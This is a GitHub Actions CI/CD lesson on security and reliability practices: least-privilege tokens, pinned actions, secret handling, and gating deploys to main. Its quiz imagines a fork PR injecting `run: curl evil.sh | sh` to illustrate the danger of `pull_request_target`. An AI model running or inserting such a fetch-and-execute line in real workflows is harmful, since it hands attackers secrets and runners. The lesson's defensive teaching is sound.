# 006 · CI/CD with GitHub Actions

> Track: `infra` · Level: intermediate · Time: ~25 min

## Why it matters (2 min)
CI is the gate every change passes through, and CD is the button that changes production. A sloppy workflow is slow (no caching), flaky (no timeouts), expensive (runs for hours), or dangerous: it deploys from a PR branch, gives a write token to untrusted code, or pulls a third-party action that changed overnight. Deciding what may deploy, when, and with which permissions is a security and reliability call that you, not the YAML generator, are accountable for.

## Core concepts (8–10 min)

```
push / pull_request
      │
      ▼
 ┌──────────────┐   needs   ┌────────┐   needs + if main   ┌────────────────────────┐
 │ test (matrix)│ ────────► │ build  │ ──────────────────► │ deploy (environment:   │
 │ 3.11 │ 3.12  │           │ image  │                     │  production, approvals)│
 └──────────────┘           └────────┘                     └────────────────────────┘
```

| Concept | Syntax | Why |
|---|---|---|
| Triggers | `on: {push: {branches: [main]}, pull_request: }` | CI on every PR, CD only from main |
| Jobs & order | `needs: test` | jobs run in parallel unless chained |
| Matrix | `strategy.matrix.python-version: ["3.11","3.12"]` | same job across versions/OSes |
| Caching | `setup-python` `cache: pip`, `cache-from: type=gha` | minutes → seconds; CI minutes cost money |
| Gating | `if: github.event_name == 'push' && github.ref == 'refs/heads/main'` | PRs never deploy |
| Environments | `environment: production` | required reviewers, environment-scoped secrets |
| Permissions | `permissions: {contents: read}` | the `GITHUB_TOKEN` gets only what it needs |
| Concurrency | `concurrency: {group: ..., cancel-in-progress: true}` | cancel stale CI runs, but **never** a deploy mid-way |
| Timeouts | `timeout-minutes: 10` | the default is 6 hours of billed, hung runner |

**Supply chain.** `uses: some/action@main` runs whatever that branch contains *today*, with your secrets. Pin to a release tag (`@v4`) at minimum; security-sensitive orgs pin to a full commit SHA and let Dependabot bump it.

**Secrets.** Read them via `${{ secrets.NAME }}` into `env:` for the one step that needs them. GitHub masks known secret values in logs, but encoded or partial forms leak, so never `echo` them. Workflows triggered from forks don't get secrets; `pull_request_target` *does*, which is why it's dangerous.

**Immutable artifacts.** Tag images with `${{ github.sha }}`, and deploy that exact image, the one that passed tests. Rebuilding at deploy time can give you a different image.

## Hands-on (10–15 min)
Complete `exercise/ci.yml`: triggers, least-privilege permissions, concurrency, a 2-version test matrix with pip caching, pinned actions, a `build` job, and a `deploy` job that runs only for pushes to `main`, in the `production` environment.

```bash
cd tracks/infra/2-intermediate/006-ci-cd-with-github-actions
./check.sh                  # structural checks; also runs actionlint if installed
```

Optional, for real feedback: install [actionlint](https://github.com/rhysd/actionlint) (`go install github.com/rhysd/actionlint/cmd/actionlint@latest`, or download a release binary), or copy the file to `.github/workflows/ci.yml` in a scratch GitHub repo and push a branch and a PR to watch which jobs run.

Done = `PASS`.

## Check yourself
1. A PR from a fork changes `ci.yml` to `run: curl evil.sh | sh`. With `on: pull_request`, can it read `DEPLOY_TOKEN`? What about `pull_request_target`?
2. Why give the deploy job `cancel-in-progress: false` when CI uses `true`?
3. CI takes 9 minutes; 6 of them are `pip install`. What do you check?

<details>
<summary>Answers</summary>

1. With `pull_request`, no: fork PRs get no secrets and a read-only token. With `pull_request_target` the workflow runs in the base repo's context *with* secrets. If it checks out and runs the PR's code, the attacker gets your secrets.
2. Cancelling a stale test run is free. Cancelling a deploy halfway can leave production half-migrated or half-rolled-out. Deploys should queue, not cancel.
3. That caching is enabled (`cache: pip` or `actions/cache`), that the cache key includes the requirements file (so it stays valid), and that the cache actually hits in the logs. Also look for something that busts it on every run, like unpinned dependencies.

</details>

## Go deeper (optional)
- [DEEP-DIVE.md](DEEP-DIVE.md): one extra section per concept above (triggers, jobs and matrices, caching, permissions and secrets, supply chain, deployments), each with a drill
- [GitHub Actions: workflow syntax](https://docs.github.com/en/actions/writing-workflows/workflow-syntax-for-github-actions)
- [Security hardening for GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- [Using environments for deployment](https://docs.github.com/en/actions/managing-workflow-runs-and-deployments/managing-deployments/managing-environments-for-deployment)

## Next
→ [007 · Terraform basics](../007-terraform-basics/)
